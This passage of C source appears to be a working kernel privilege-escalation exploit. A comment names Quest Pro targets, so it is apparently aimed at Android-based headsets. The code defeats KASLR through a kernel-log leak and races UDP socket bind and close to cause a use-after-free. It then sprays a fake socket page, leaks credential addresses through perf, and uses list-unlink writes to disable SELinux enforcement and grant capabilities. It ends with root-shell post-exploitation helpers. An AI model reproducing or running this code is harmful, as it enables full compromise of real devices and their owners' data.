		fprintf(stderr, "[-] failed to parse x28 from kernel log\n");
		return -1;
	}
	g_kbase = x28 - g_t.ctype;
	if (((g_kbase - g_t.text_static) & (g_t.kaslr_alignment - 1)) != 0 ||
	    (g_kbase >> 40) != 0xffffffULL) {
		fprintf(stderr, "[-] suspicious kbase=%#llx (x28=%#llx)\n",
			(unsigned long long)g_kbase, (unsigned long long)x28);
		return -1;
	}
	printf("[+] KASLR: %s=%#llx  _text=%#llx\n", g_t.kaslr_leak_register,
	       (unsigned long long)x28, (unsigned long long)g_kbase);
	return 0;
}

/* ------------------------------------------------------------------ */
/* fake sock page                                                      */
/* ------------------------------------------------------------------ */

static inline void tp16(uint8_t *t, size_t off, uint16_t v)
{
	memcpy(t + off, &v, 2);
}

static inline void tp32(uint8_t *t, size_t off, uint32_t v)
{
	memcpy(t + off, &v, 4);
}

static inline void tp64(uint8_t *t, size_t off, uint64_t v)
{
	memcpy(t + off, &v, 8);
}

static void build_fake_page(void)
{
	uint8_t *t = calloc(1, (size_t)g_t.fake_slot_size);
	size_t i;
	uint64_t selinux;

	if (!t) {
		fprintf(stderr, "[-] out of memory (fake slot)\n");
		exit(1);
	}
	selinux = g_kbase + g_t.selinux_state;
	/* sock_common */
	tp16(t, g_t.sock_skc_family, AF_INET);              /* skc_family */
	tp64(t, g_t.sock_skc_prot, g_kbase + g_t.udp_prot); /* skc_prot */
	tp64(t, g_t.sock_skc_net, g_kbase + g_t.init_net);  /* skc_net */
	tp64(t, g_t.sock_skc_flags, 0);                     /* not SOCK_DEAD */
	if (g_phase == 1) {
		/*
		 * Phase 1 keeps SELinux initialized and only makes it permissive:
		 *  - skc_node write: zero enforcing/checkreqprot/policycap[0..4]
		 *  - udp_portaddr_node write: low byte 0x01 -> initialized=1
		 * udp_lib_unhash() performs skc_node first, then portaddr_node.
		 * The high bytes of the pointer temporarily land in policycap[],
		 * which is harmless while enforcing==0; the normal policy reload
		 * after root restores them from the policy.
		 */
		tp64(t, g_t.sock_skc_portaddr_node,
		     g_kbase + g_t.modprobe_path + g_t.init_ptr_addend);
		tp64(t, g_t.sock_skc_portaddr_node + 8,
		     selinux + g_t.selinux_initialized);
		tp64(t, g_t.sock_skc_node, 0);
		tp64(t, g_t.sock_skc_node + 8, selinux + g_t.selinux_enforcing);
	} else if (g_phase == 3) {
		/*
		 * Phase 3: raise cap_bset and clear Q2's locked SECURE_NOROOT.
		 * Each hlist deletion stores next into *pprev and writes pprev
		 * into next->pprev (i.e. next+8).  The skc_node deletion writes
		 * a writable pointer into cap_bset.  The portaddr deletion writes
		 * an aligned writable pointer at cred->securebits: its low 32 bits
		 * clear securebits and its high 32 bits become the low half of
		 * cap_inheritable (the upper half stays zero).  The +8 stores land
		 * in modprobe_path scratch or cred allocation padding.
		 */
		tp64(t, g_t.sock_skc_portaddr_node, g_cap_securebits_val);
		tp64(t, g_t.sock_skc_portaddr_node + 8,
		     g_cred_addr + g_t.cred_securebits);
		tp64(t, g_t.sock_skc_node, g_cap_mask_bset);
		tp64(t, g_t.sock_skc_node + 8,
		     g_cred_addr + g_t.cred_cap_bset);
	} else {
		tp64(t, g_t.sock_skc_portaddr_node, g_cap_val + g_t.v2_delta);
		tp64(t, g_t.sock_skc_portaddr_node + 8,
		     g_cred_addr + g_t.cred_cap_permitted);
		tp64(t, g_t.sock_skc_node, g_cap_val);
		tp64(t, g_t.sock_skc_node + 8,
		     g_cred_addr + g_t.cred_cap_effective);
	}
	tp32(t, g_t.sock_skc_refcnt, 0x100);                /* skc_refcnt */
	/* receive queue scratch: keep SOCK_DEAD/queue paths benign */
	tp64(t, g_t.sock_sk_receive_queue + g_t.sk_buff_head_prev,
	     g_kbase + g_t.modprobe_path + g_t.scratch_addend);
	tp32(t, g_t.sock_sk_receive_queue + g_t.sk_buff_head_lock, 0);
	/* backlog / rmem / buffers */
	tp32(t, g_t.sock_sk_rmem_alloc, 0);
	tp32(t, g_t.sock_sk_forward_alloc, 0x7fffffff);
	tp32(t, g_t.sock_sk_rcvbuf, 0x7fffffff);
	tp64(t, g_t.sock_sk_filter, 0);
	/* callbacks */
	tp64(t, g_t.sock_sk_data_ready, g_kbase + g_t.sk_data_ready_target);
	tp64(t, g_t.sock_sk_reuseport_cb, 0);
	/* inet fields */
	tp16(t, g_t.inet_cmsg_flags, 0);
	for (i = 0; i < g_fake_page_size; i++)
		g_fake_page[i] = t[i % (size_t)g_t.fake_slot_size];
	free(t);
}

static int setup_unix_reclaim(void)
{
	int i;

	g_unix_drain = malloc((size_t)g_fake_page_size);
	if (!g_unix_drain) {
		fprintf(stderr, "[-] out of memory (unix drain buffer)\n");
		return -1;
	}
	for (i = 0; i < g_spray; i++) {
		int sv[2];
		int bufsz = 1 << 20;

		g_unix_tx[i] = -1;
		g_unix_rx[i] = -1;
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
			fprintf(stderr, "[-] AF_UNIX socketpair %d failed errno=%d\n",
				i, errno);
			goto fail;
		}
		g_unix_tx[i] = sv[0];
		g_unix_rx[i] = sv[1];
		setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
		setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof(bufsz));
	}
	return 0;

fail:
	for (i = 0; i < g_spray; i++) {
		if (g_unix_tx[i] >= 0)
			close(g_unix_tx[i]);
		if (g_unix_rx[i] >= 0)
			close(g_unix_rx[i]);
		g_unix_tx[i] = g_unix_rx[i] = -1;
	}
	free(g_unix_drain);
	g_unix_drain = NULL;
	return -1;
}

/* ------------------------------------------------------------------ */
/* worker threads                                                      */
/* ------------------------------------------------------------------ */

static void warm_flags_line(int fd)
{
	int v = 0;
	socklen_t len = sizeof(v);

	getsockopt(fd, SOL_SOCKET, SO_TIMESTAMP_OLD, &v, &len);
}

static void *binder_thread(void *arg)
{
	(void)arg;
	pin_cpu(5);
	setpriority(PRIO_PROCESS, 0, 0);
	for (;;) {
		uint64_t exp = 0;
		ssize_t n;
		int fd, r, e;
		struct sockaddr_in sa;

		g_binder_ready = 1;
		__sync_synchronize();
		n = read(g_tfd, &exp, sizeof(exp));
		g_binder_ready = 0;
		if (g_stop)
			break;
		if (n != (ssize_t)sizeof(exp))
			continue;
		fd = g_bfd;
		memset(&sa, 0, sizeof(sa));
		sa.sin_family = AF_INET;
		sa.sin_addr.s_addr = htonl(INADDR_ANY);
		sa.sin_port = 0;
		errno = 0;
		r = bind(fd, (struct sockaddr *)&sa, sizeof(sa));
		e = errno;
		g_bret = r;
		g_berrno = e;
		__sync_synchronize();
		g_done_seq = g_arm_seq;
	}
	return NULL;
}

static void *race_thread(void *arg)
{
	int seen = 0;

	(void)arg;
	pin_cpu(5);
	setpriority(PRIO_PROCESS, 0, 19);
	for (;;) {
		int fd, seq;
		uint64_t to_ns;
		struct itimerspec its;
		struct timespec ts;
		uint64_t lim, t0;

		while (!g_stop && g_race_req == seen)
			__asm__ volatile("nop" ::: "memory");
		if (g_stop)
			break;
		seen = g_race_req;
		fd = g_bfd;
		to_ns = g_timeout_ns_cur;
		while (!g_binder_ready && !g_stop)
			__asm__ volatile("yield");
		warm_flags_line(fd);
		memset(&its, 0, sizeof(its));
		its.it_value.tv_sec = (time_t)(to_ns / 1000000000ULL);
		its.it_value.tv_nsec = (long)(to_ns % 1000000000ULL);
		seq = ++g_arm_seq;
		__sync_synchronize();
		timerfd_settime(g_tfd, 0, &its, NULL);
		spin_ns(g_spin_ns);
		ioctl(fd, SIOCGSTAMPNS, &ts);
		t0 = rd_cnt();
		lim = ns_ticks(2000000ULL);
		while (g_done_seq != seq && rd_cnt() - t0 < lim)
			__asm__ volatile("nop" ::: "memory");
		while (g_done_seq != seq && !g_stop)
			__asm__ volatile("nop" ::: "memory");
		__sync_synchronize();
		g_race_done = seen;
	}
	return NULL;
}

static void *bouncer_thread(void *arg)
{
	int toggle = 0;

	(void)arg;
	pin_cpu(4);
	setpriority(PRIO_PROCESS, 0, 0);
	while (!g_stop) {
		int fd;
		int v;

		fd = g_cur_fd;
		if (fd < 0) {
			__asm__ volatile("nop" ::: "memory");
			continue;
		}
		v = toggle;
		toggle ^= 1;
		setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &v, sizeof(v));
		__sync_fetch_and_add(&g_bounce_count, 1);
	}
	return NULL;
}

static int ureg_once(int *out_fd, void **out_map)
{
	struct io_uring_params p;
	int fd;
	void *map;

	memset(&p, 0, sizeof(p));
	p.flags = IORING_SETUP_CQSIZE;
	p.cq_entries = 512;
	fd = (int)syscall(__NR_io_uring_setup, 512, &p);
	if (fd < 0)
		return -1;
	map = mmap(NULL, (size_t)g_fake_page_size, PROT_READ | PROT_WRITE,
		   MAP_SHARED | MAP_POPULATE, fd, IORING_OFF_SQES);
	if (map == MAP_FAILED) {
		close(fd);
		return -1;
	}
	*out_fd = fd;
	*out_map = map;
	return 0;
}

static void *closer_thread(void *arg)
{
	int seen = 0;
	int wfd;
	void *wmap;

	(void)arg;
	pin_cpu(2);
	setpriority(PRIO_PROCESS, 0, 0);
	if (g_reclaim_mode == RECLAIM_AF_UNIX) {
		/*
		 * Warm the per-CPU skbuff/kmalloc caches with a tiny stream
		 * message.  The 32 KB reclaim send below must have the order-3
		 * page-frag allocation follow only order-0/512-byte skb head
		 * allocations, not a cold-cache slab allocation.
		 */
		for (int i = 0; i < g_spray; i++) {
			char w[64] = {0};
			char r[64];

			if (send(g_unix_tx[i], w, sizeof(w),
				 MSG_DONTWAIT | MSG_NOSIGNAL) > 0)
				recv(g_unix_rx[i], r, sizeof(r), 0);
		}
	} else {
		/* warm up io_uring setup path */
		for (int i = 0; i < 4; i++) {
			if (ureg_once(&wfd, &wmap) == 0) {
				memset(wmap, 0, (size_t)g_fake_page_size);
				munmap(wmap, (size_t)g_fake_page_size);
				close(wfd);
			}
		}
	}
	for (;;) {
		int fd, count, i;
		uint64_t delay, t0;

		while (!g_stop && g_close_req == seen)
			__asm__ volatile("nop" ::: "memory");
		if (g_stop)
			break;
		seen = g_close_req;
		fd = g_close_fd;
		delay = g_close_delay;
		while (!g_stop && g_send_seq != seen)
			__asm__ volatile("nop" ::: "memory");
		t0 = g_send_ts;
		{
			uint64_t ticks = ns_ticks(delay);

			while (rd_cnt() - t0 < ticks)
				__asm__ volatile("nop" ::: "memory");
		}
		close(fd);
		count = 0;
		if (g_reclaim_mode == RECLAIM_AF_UNIX) {
			/*
			 * AF_UNIX SOCK_STREAM with a 32768-byte send:
			 *   data_len = PAGE_ALIGN(size - SKB_MAX_HEAD(0)) = 32768
			 *   header_len = size - data_len = 0
			 * alloc_skb_with_frags() therefore allocates one order-3
			 * page fragment and copies the user buffer at offset 0.
			 * The skb stays queued on the receiver until cleanup.
			 */
			for (i = 0; i < g_spray; i++) {
				ssize_t n;

				n = send(g_unix_tx[i], g_fake_page,
					 (size_t)g_fake_page_size,
					 MSG_DONTWAIT | MSG_NOSIGNAL);
				if (n > 0)
					count++;
			}
		} else {
			for (i = 0; i < g_spray; i++) {
				int ufd;
				void *map;

				if (ureg_once(&ufd, &map) != 0)
					break;
				memcpy(map, g_fake_page, (size_t)g_fake_page_size);
				g_spray_fd[count] = ufd;
				g_spray_map[count] = map;
				count++;
			}
		}
		g_spray_count = count;
		__sync_synchronize();
		g_close_done = seen;
		/* keep the mappings until the orchestrator cleans up */
		while (!g_stop && g_close_req == seen)
			__asm__ volatile("nop" ::: "memory");
		if (g_stop)
			break;
	}
	return NULL;
}

/* ------------------------------------------------------------------ */
/* filters                                                             */
/* ------------------------------------------------------------------ */

static int attach_nlattr_filter(int fd, int nscan)
{
	struct sock_filter *ins;
	struct sock_fprog prog;
	int i, k = 0, r;

	ins = calloc((size_t)nscan * 2 + 3, sizeof(*ins));
	if (!ins)
		return -1;
	ins[k].code = BPF_LDX | BPF_IMM;
	ins[k++].k = 0x1234;
	for (i = 0; i < nscan; i++) {
		ins[k].code = BPF_LD | BPF_IMM;
		ins[k++].k = 8;
		ins[k].code = BPF_LD | BPF_W | BPF_ABS;
		ins[k++].k = (unsigned int)(SKF_AD_OFF + SKF_AD_NLATTR);
	}
	ins[k].code = BPF_RET | BPF_K;
	ins[k++].k = 0xffff;
	prog.len = (unsigned short)k;
	prog.filter = ins;
	r = setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog, sizeof(prog));
	free(ins);
	return r;
}

static uint64_t perf_cred_leak(uid_t target_uid)
{
	struct perf_event_attr pe;
	struct perf_event_mmap_page *meta;
	void *map = MAP_FAILED;
	uint64_t found = 0, head, tail;
	uint32_t raw_size;
	int fd, id, n_pages = 16, samples = 0;
	long pgsz = sysconf(_SC_PAGESIZE);
	size_t len, dsize;
	char *data;
	long sr;

	id = read_int_file("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id");
	if (id < 0) {
		fprintf(stderr, "[-] kmem_cache_alloc tracepoint id unavailable\n");
		return 0;
	}
	memset(&pe, 0, sizeof(pe));
	pe.type = PERF_TYPE_TRACEPOINT;
	pe.size = sizeof(pe);
	pe.config = (uint64_t)id;
	pe.sample_period = 1;
	pe.sample_type = PERF_SAMPLE_RAW;
	pe.wakeup_events = 1;
	pe.disabled = 1;
	pe.exclude_kernel = 0;
	pe.exclude_hv = 1;
	fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
	if (fd < 0) {
		fprintf(stderr, "[-] perf cred leak open errno=%d (%s)\n", errno,
			strerror(errno));
		return 0;
	}
	len = (size_t)(1 + n_pages) * (size_t)pgsz;
	map = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
	if (map == MAP_FAILED) {
		fprintf(stderr, "[-] perf cred leak mmap errno=%d\n", errno);
		close(fd);
		return 0;
	}
	meta = map;
	ioctl(fd, PERF_EVENT_IOC_RESET, 0);
	ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
	errno = 0;
	sr = syscall(SYS_setuid, target_uid);
	if (sr != 0)
		fprintf(stderr, "[!] raw setuid(%u) -> %ld errno=%d\n",
			(unsigned)target_uid, sr, errno);
	ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
	__sync_synchronize();
	head = meta->data_head;
	tail = meta->data_tail;
	dsize = (size_t)n_pages * (size_t)pgsz;
	data = (char *)map + pgsz;
	while (tail < head) {
		uint8_t hdr[8];
		uint8_t rec[2048];
		struct perf_event_header *ph = (struct perf_event_header *)hdr;
		uint64_t off = tail % dsize;

		if (off + 8 > dsize) {
			size_t a = (size_t)(dsize - off);

			memcpy(hdr, data + off, a);
			memcpy(hdr + a, data, 8 - a);
		} else {
			memcpy(hdr, data + off, 8);
		}
		if (ph->size < 8)
			break;
		if (ph->size > sizeof(rec)) {
			tail += ph->size;
			continue;
		}
		off = tail % dsize;
		if (off + ph->size <= dsize) {
			memcpy(rec, data + off, ph->size);
		} else {
			size_t a = (size_t)(dsize - off);

			memcpy(rec, data + off, a);
			memcpy(rec + a, data, ph->size - a);
		}
		if (ph->type == PERF_RECORD_SAMPLE && ph->size >= 12) {
			uint8_t *raw = rec + 12;
			uint64_t cs, ptr, breq, balloc;

			raw_size = *(uint32_t *)(rec + 8);
			if (raw_size >= 44 && 12 + raw_size <= ph->size) {
				cs = *(uint64_t *)(raw + 8);
				ptr = *(uint64_t *)(raw + 16);
				breq = *(uint64_t *)(raw + 24);
				balloc = *(uint64_t *)(raw + 32);
				samples++;
				if (g_verbose || breq == g_t.cred_size)
					printf("[*] kmem sample cs=%#llx ptr=%#llx "
					       "req=%llu alloc=%llu\n",
					       (unsigned long long)cs,
					       (unsigned long long)ptr,
					       (unsigned long long)breq,
					       (unsigned long long)balloc);
				if (breq == g_t.cred_size &&
				    balloc == g_t.cred_alloc_size &&
				    cs == g_kbase + g_t.prepare_creds_alloc_callsite)
					found = ptr;
			}
		}
		tail += ph->size;
	}
	meta->data_tail = head;
	munmap(map, len);
	close(fd);
	if (!found)
		fprintf(stderr, "[-] cred leak: no prepare_creds alloc "
			"(samples=%d)\n", samples);
	return found;
}

/* ------------------------------------------------------------------ */
/* 4.19 Q2 / Quest Pro Phase 3: raise cap_bset + cap_inheritable        */
/* ------------------------------------------------------------------ */

/*
 * The capability masks written into cred are kernel pointers (they must be
 * valid writable addresses for the hlist "next->pprev = pprev" store).  Use
 * pointer address bits as the masks and pick two writable pointers whose union
 * covers the capabilities needed by the root exec/post-ex.
 */
struct cap_prio {
	unsigned char bit;
	const char *name;
	unsigned char weight;
};

static const struct cap_prio g_cap_prio[] = {
	{0, "CHOWN", 2}, {1, "DAC_OVERRIDE", 5},
	{2, "DAC_READ_SEARCH", 1}, {3, "FOWNER", 3},
	{4, "FSETID", 2}, {5, "KILL", 1},
	{6, "SETGID", 3}, {7, "SETUID", 3},
	{8, "SETPCAP", 1}, {9, "LINUX_IMMUTABLE", 1},
	{10, "NET_BIND_SERVICE", 1}, {11, "NET_BROADCAST", 1},
	{12, "NET_ADMIN", 1}, {13, "NET_RAW", 1},
	{14, "IPC_LOCK", 1}, {15, "IPC_OWNER", 1},
	{16, "SYS_MODULE", 1}, {17, "SYS_RAWIO", 1},
	{18, "SYS_CHROOT", 2}, {19, "SYS_PTRACE", 1},
	{20, "SYS_PACCT", 1}, {21, "SYS_ADMIN", 8},
	{22, "SYS_BOOT", 1}, {23, "SYS_NICE", 1},
	{24, "SYS_RESOURCE", 1}, {25, "SYS_TIME", 1},
	{26, "SYS_TTY_CONFIG", 1}, {27, "MKNOD", 3},
	{28, "LEASE", 1}, {29, "AUDIT_WRITE", 2},
	{30, "AUDIT_CONTROL", 1}, {31, "SETFCAP", 4},
	{32, "MAC_OVERRIDE", 4}, {33, "MAC_ADMIN", 5},
	{34, "SYSLOG", 1}, {35, "WAKE_ALARM", 1},
	{36, "BLOCK_SUSPEND", 1}, {37, "AUDIT_READ", 1},
};

static int read_cap_status(uint64_t *bnd, uint64_t *inh)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];
	unsigned long long b = 0, i = 0;
	int got_b = 0, got_i = 0;

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "CapBnd:", 7)) {
			if (sscanf(line + 7, "%llx", &b) == 1)
				got_b = 1;
		} else if (!strncmp(line, "CapInh:", 7)) {
			if (sscanf(line + 7, "%llx", &i) == 1)
				got_i = 1;
		}
	}
	fclose(f);
	if (!got_b || !got_i)
		return -1;
	if (bnd)
		*bnd = (uint64_t)b;
	if (inh)
		*inh = (uint64_t)i;
	return 0;
}

static int cap_union_score(uint64_t u)
{
	int score = __builtin_popcountll(u & CAP_LOW_MASK);
	size_t i;

	for (i = 0; i < sizeof(g_cap_prio) / sizeof(g_cap_prio[0]); i++)
		if (u & (1ULL << g_cap_prio[i].bit))
			score += g_cap_prio[i].weight;
	return score;
}

static const char *cap_name(unsigned bit)
{
	size_t i;

	for (i = 0; i < sizeof(g_cap_prio) / sizeof(g_cap_prio[0]); i++)
		if (g_cap_prio[i].bit == bit)
			return g_cap_prio[i].name;
	return "?";
}

static uint64_t cap_critical_mask(void)
{
	static const unsigned char critical[] = {
		0, 1, 3, 4, 6, 7, 18, 21, 27, 31, 33,
	};
	uint64_t m = 0;
	size_t i;

	for (i = 0; i < sizeof(critical); i++)
		m |= 1ULL << critical[i];
	return m;
}

static void print_cap_mask_missing(uint64_t u)
{
	static const unsigned char critical[] = {
		0, 1, 3, 4, 6, 7, 18, 21, 27, 31, 33,
	};
	int first = 1;
	size_t i;

	for (i = 0; i < sizeof(critical); i++) {
		unsigned bit = critical[i];

		if (!(u & (1ULL << bit))) {
			if (first) {
				fprintf(stderr, "[!] cap mask lacks critical:");
				first = 0;
			}
			fprintf(stderr, " %s", cap_name(bit));
		}
	}
	if (!first)
		fprintf(stderr, "\n");
}

static int best_cap_masks_for_cred(uint64_t cred_addr, uint64_t initial_inh,
				   uint64_t *securebits_out,
				   uint64_t *bset_out, uint64_t *union_out,
				   int *score_out)
{
	uint64_t modbase = g_kbase + g_t.modprobe_path;
	uint64_t cred_lo = g_t.cred_size;
	uint64_t cred_hi = g_t.cred_alloc_size - 16;
	uint64_t io, co, best_u = 0, best_sb = 0, best_bset = 0;
	int best_score = -1;

	if (cred_hi < cred_lo || g_t.cred_alloc_size < g_t.cred_size + 16) {
		fprintf(stderr, "[-] target cred padding is too small for cap masks\n");
		return -1;
	}
	/* The securebits pointer must clear securebits[5:0], hence 64-byte aligned. */
	for (io = 0; io <= 0xf0; io++) {
		uint64_t msb = modbase + io;
		uint64_t inh;

		if (msb & 0x3f)
			continue;
		inh = (initial_inh & 0xffffffff00000000ULL) |
		      ((msb >> 32) & 0xffffffffULL);
		for (co = 0; co <= 0xf0; co++) {
			uint64_t mbset = modbase + co;
			uint64_t u = (mbset | inh) & CAP_LOW_MASK;
			int score = cap_union_score(u);

			if (score > best_score) {
				best_score = score;
				best_u = u;
				best_sb = msb;
				best_bset = mbset;
			}
		}
		for (co = cred_lo; co <= cred_hi; co++) {
			uint64_t mbset = cred_addr + co;
			uint64_t u = (mbset | inh) & CAP_LOW_MASK;
			int score = cap_union_score(u);

			if (score > best_score) {
				best_score = score;
				best_u = u;
				best_sb = msb;
				best_bset = mbset;
			}
		}
	}
	if (best_score < 0) {
		fprintf(stderr, "[-] no writable pointer pair for cap masks\n");
		return -1;
	}
	if (securebits_out)
		*securebits_out = best_sb;
	if (bset_out)
		*bset_out = best_bset;
	if (union_out)
		*union_out = best_u;
	if (score_out)
		*score_out = best_score;
	return 0;
}

static int setup_cap_raise_phase3(void)
{
	uint64_t bnd = 0, inh = 0, msb = 0, mbset = 0, u = 0;
	int score = -1, valid = 0, accepted = 0;
	int try;

	if (read_cap_status(&bnd, &inh) != 0) {
		fprintf(stderr, "[-] cannot read capability status before phase 3\n");
		return -1;
	}
	printf("[*] phase3: current CapBnd=%#llx CapInh=%#llx; selecting root cred/masks\n",
	       (unsigned long long)bnd, (unsigned long long)inh);
	/*
	 * Phase 2's setuid(0) allocated a new current cred.  Re-leak it, and if
	 * the resulting pointer address space cannot provide all critical
	 * capability bits (bits 32/33 and low-byte bits depend on the object
	 * address), allocate another cred with setuid(0) and try again.
	 */
	for (try = 0; try < 64; try++) {
		uint64_t cred = perf_cred_leak(0);
		uint64_t inh_after;

		valid = 0;
		if (!cred)
			continue;
		if (best_cap_masks_for_cred(cred, inh, &msb, &mbset, &u,
					    &score) != 0)
			continue;
		inh_after = (inh & 0xffffffff00000000ULL) |
			    ((msb >> 32) & 0xffffffffULL);
		valid = 1;
		g_cred_addr = cred;
		g_cap_securebits_val = msb;
		g_cap_mask_bset = mbset;
		g_cap_expected_inh = inh_after;
		printf("[*] phase3 try %d: cred=%#llx union=%#llx score=%d\n",
		       try + 1, (unsigned long long)cred,
		       (unsigned long long)u, score);
		if ((u & cap_critical_mask()) == cap_critical_mask()) {
			accepted = 1;
			break;
		}
	}
	if (!valid) {
		fprintf(stderr, "[-] phase3 root cred/mask selection failed\n");
		return -1;
	}
	g_cap_signal_cap = -1;
	for (unsigned c = 0; c <= CAP_TABLE_LAST; c++) {
		if ((g_cap_mask_bset & (1ULL << c)) &&
		    !(bnd & (1ULL << c))) {
			g_cap_signal_cap = (int)c;
			break;
		}
	}
	if (g_cap_signal_cap < 0) {
		for (unsigned c = 0; c <= CAP_TABLE_LAST; c++) {
			if (g_cap_mask_bset & (1ULL << c)) {
				g_cap_signal_cap = (int)c;
				break;
			}
		}
	}
	if (g_cap_signal_cap < 0) {
		fprintf(stderr, "[-] selected cap_bset pointer has no capability bits\n");
		return -1;
	}
	g_phase = 3;
	build_fake_page();
	printf("[+] phase3: root cred=%#llx cap_bset_val=%#llx securebits_val=%#llx "
	       "cap_inheritable=%#llx union=%#llx (%d caps) signal_cap=%s\n",
	       (unsigned long long)g_cred_addr,
	       (unsigned long long)g_cap_mask_bset,
	       (unsigned long long)g_cap_securebits_val,
	       (unsigned long long)g_cap_expected_inh,
	       (unsigned long long)u, __builtin_popcountll(u),
	       cap_name((unsigned)g_cap_signal_cap));
	if (!accepted)
		fprintf(stderr, "[!] no root cred/mask candidate covered every critical "
			"capability after 64 tries\n");
	print_cap_mask_missing(u);
	return 0;
}

static int cap_raise_done(void)
{
	uint64_t bnd = 0, inh = 0;
	uint32_t securebits;

	if (g_cap_signal_cap >= 0 &&
	    prctl(PR_CAPBSET_READ, g_cap_signal_cap, 0, 0, 0) != 1)
		return 0;
	if (read_cap_status(&bnd, &inh) != 0)
		return 0;
	if ((bnd & CAP_LOW_MASK) != (g_cap_mask_bset & CAP_LOW_MASK) ||
	    inh != g_cap_expected_inh)
		return 0;
	securebits = (uint32_t)prctl(PR_GET_SECUREBITS, 0, 0, 0, 0);
	if (securebits != (uint32_t)g_cap_securebits_val)
		return 0;
	return 1;
}

/* ------------------------------------------------------------------ */
/* attempt loop                                                        */
/* ------------------------------------------------------------------ */

static int pool[MAX_POOL];

static int make_attempt(int attempt)
{
	int n = g_pool_n;
	int i, victim, port;
	struct sockaddr_in sa;
	socklen_t sl = sizeof(sa);
	int req, seq;
	uint64_t t0, lim;
	unsigned int bc;

	if (n > MAX_POOL)
		n = MAX_POOL;
	for (i = 0; i < n; i++) {
		pool[i] = socket(AF_INET, SOCK_DGRAM, 0);
		if (pool[i] < 0) {
			fprintf(stderr, "[!] socket pool exhausted at %d errno=%d\n",
				i, errno);
			break;
		}
	}
	if (i < 64) {
		for (int j = 0; j < i; j++)
			close(pool[j]);
		return -1;
	}
	n = i;
	victim = pool[n / 2];
	if (attach_nlattr_filter(victim, g_scans) != 0) {
		fprintf(stderr, "[!] filter attach errno=%d\n", errno);
		for (i = 0; i < n; i++)
			close(pool[i]);
		return -1;
	}
	for (i = 0; i < n; i++) {
		if (pool[i] != victim)
			close(pool[i]);
	}

	g_bfd = victim;
	g_cur_fd = victim;
	__sync_synchronize();
	bc = g_bounce_count;
	t0 = rd_cnt();
	lim = ns_ticks(2000000ULL);
	while (g_bounce_count == bc && rd_cnt() - t0 < lim)
		__asm__ volatile("nop" ::: "memory");
	g_spin_ns = g_spin_base_ns +
		    (uint64_t)(((uint32_t)attempt * 2654435761u) %
			       (uint32_t)g_spin_period) * g_spin_step_ns;
	g_timeout_ns_cur = g_timeout_ns;
	req = ++g_race_req;
	__sync_synchronize();
	t0 = rd_cnt();
	lim = ns_ticks(500000000ULL);
	while (g_race_done != req && rd_cnt() - t0 < lim)
		__asm__ volatile("nop" ::: "memory");
	g_cur_fd = -1;
	if (g_race_done != req || g_bret != 0) {
		close(victim);
		return 0;
	}

	memset(&sa, 0, sizeof(sa));
	sl = sizeof(sa);
	if (getsockname(victim, (struct sockaddr *)&sa, &sl) != 0) {
		close(victim);
		return 0;
	}
	port = ntohs(sa.sin_port);
	if (!port) {
		close(victim);
		return 0;
	}

	seq = ++g_close_req;
	g_close_fd = victim;
	g_close_delay = g_close_delay_ns;
	__sync_synchronize();
	g_send_ts = rd_cnt();
	__sync_synchronize();
	g_send_seq = seq;

	/* send one big attribute-tiled datagram; the RX filter parks ~hundreds us */
	{
		struct sockaddr_in dst;

		memset(&dst, 0, sizeof(dst));
		dst.sin_family = AF_INET;
		dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		dst.sin_port = htons((uint16_t)port);
		sendto(g_txfd, g_attr_buf, (size_t)g_attr_len, 0,
		       (struct sockaddr *)&dst, sizeof(dst));
	}
	t0 = rd_cnt();
	lim = ns_ticks(1000000000ULL);
	while (g_close_done != seq && rd_cnt() - t0 < lim)
		__asm__ volatile("nop" ::: "memory");
	if (g_close_done != seq) {
		fprintf(stderr, "[!] closer timeout\n");
		return -1;
	}

	return 0;
}

static void cleanup_spray(void)
{
	int count = g_spray_count;

	if (g_reclaim_mode == RECLAIM_AF_UNIX) {
		for (int i = 0; i < count; i++) {
			for (;;) {
				ssize_t n = recv(g_unix_rx[i], g_unix_drain,
						 (size_t)g_fake_page_size,
						 MSG_DONTWAIT);
				if (n <= 0)
					break;
			}
		}
		g_spray_count = 0;
		return;
	}
	for (int i = 0; i < count; i++) {
		void *map = (void *)g_spray_map[i];
		int fd = g_spray_fd[i];

		if (map && map != MAP_FAILED)
			munmap(map, (size_t)g_fake_page_size);
		if (fd >= 0)
			close(fd);
		g_spray_map[i] = NULL;
		g_spray_fd[i] = -1;
	}
	g_spray_count = 0;
}

/* ------------------------------------------------------------------ */
/* post-exploitation helpers                                           */
/* ------------------------------------------------------------------ */

static void run_root_shell(const char *cmd)
{
	pid_t p = fork();

	if (p == 0) {
		execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
		_exit(127);
	}
	if (p > 0)
		waitpid(p, NULL, 0);
}

static unsigned char *read_whole_file(const char *path, size_t *out_len)
{
	int fd = open(path, O_RDONLY);
	size_t cap = 4 * 1024 * 1024, len = 0;
	unsigned char *buf;

	if (fd < 0)
		return NULL;
	buf = malloc(cap + 1);
	if (!buf) {
		close(fd);
		return NULL;
	}
	for (;;) {
		ssize_t n;

		if (len == cap) {
			unsigned char *nb;

			cap *= 2;
			nb = realloc(buf, cap + 1);
			if (!nb) {
				free(buf);
				close(fd);
				return NULL;
			}
			buf = nb;
		}
		n = read(fd, buf + len, cap - len);
		if (n < 0) {
			if (errno == EINTR)
				continue;
			free(buf);
			close(fd);
			return NULL;
		}
		if (n == 0)
			break;
		len += (size_t)n;
	}
	close(fd);
	buf[len] = 0;
	if (out_len)
		*out_len = len;
	return buf;
}

static int file_contains(const char *path, const char *needle)
{
	size_t len = 0;
	unsigned char *buf = read_whole_file(path, &len);
	int found = 0;

	if (buf) {
		found = strstr((char *)buf, needle) != NULL;
		free(buf);
	}
	return found;
}

static int write_blob(const char *path, const void *data, size_t len)
{
	const unsigned char *p = data;
